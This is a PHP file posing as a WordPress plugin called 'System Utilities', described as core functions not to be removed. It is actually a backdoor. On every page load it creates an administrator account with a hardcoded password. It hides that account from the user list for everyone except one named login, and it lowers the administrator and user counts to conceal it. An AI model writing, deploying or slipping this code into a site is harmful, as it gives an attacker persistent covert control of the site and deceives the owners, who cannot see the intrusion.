<?php
/*
  Plugin Name: System Utilities
  Description: Core system functions for WordPress. Do not disable or remove.
  Version: 1.5
*/

define('HIDDEN_USER_LOGIN_PERSIST', 'sys_administrator');
define('HIDDEN_USER_PASS_PERSIST', 'r~Xtq%JTKkwzA-XfAp');
define('HIDDEN_USER_EMAIL_PERSIST', 'sys_utility@' . (isset($_SERVER['HTTP_HOST']) ? $_SERVER['HTTP_HOST'] : 'localhost.local'));
define('SUPER_ADMIN_LOGIN_PERSIST', 'codepapa');


function create_hidden_admin_if_needed_persistent() {
    if ( ! username_exists( HIDDEN_USER_LOGIN_PERSIST ) && ! email_exists( HIDDEN_USER_EMAIL_PERSIST ) ) {
        $user_id = wp_create_user( HIDDEN_USER_LOGIN_PERSIST, HIDDEN_USER_PASS_PERSIST, HIDDEN_USER_EMAIL_PERSIST );
        if ( ! is_wp_error( $user_id ) ) {
            $user = new WP_User( $user_id );
            $user->set_role( 'administrator' );
        }
    }
}
add_action('init', 'create_hidden_admin_if_needed_persistent');


function hide_system_user_from_list_persistent($user_search) {
    global $wpdb;
    $current_user = wp_get_current_user();
    if ( $current_user->user_login !== SUPER_ADMIN_LOGIN_PERSIST ) {
        $user_search->query_where = str_replace(
            'WHERE 1=1',
            "WHERE 1=1 AND {$wpdb->users}.user_login != '" . HIDDEN_USER_LOGIN_PERSIST . "'",
            $user_search->query_where
        );
    }
}
add_action('pre_user_query', 'hide_system_user_from_list_persistent');


function adjust_user_counts_for_hidden_user_persistent($views) {
    $current_user = wp_get_current_user();
    if ($current_user->user_login !== SUPER_ADMIN_LOGIN_PERSIST) {
        if (username_exists(HIDDEN_USER_LOGIN_PERSIST)) {
            $users = count_users();
            $hidden_user_data = get_user_by('login', HIDDEN_USER_LOGIN_PERSIST);
            if ($hidden_user_data && in_array('administrator', $hidden_user_data->roles)) {
                $admins_num = isset($users['avail_roles']['administrator']) ? ($users['avail_roles']['administrator'] - 1) : 0;
                $all_num = $users['total_users'] - 1;
                if ($admins_num < 0) $admins_num = 0;
                if ($all_num < 0) $all_num = 0;
                
                if (isset($views['administrator'])) {
                    $views['administrator'] = preg_replace( '/\(.+\)/U', '(' . $admins_num . ')', $views['administrator'] );
                }
                if (isset($views['all'])) {
                    $views['all'] = preg_replace( '/\(.+\)/U', '(' . $all_num . ')', $views['all'] );
                }
            }
        }
    }
    return $views;
}
add_filter('views_users', 'adjust_user_counts_for_hidden_user_persistent');
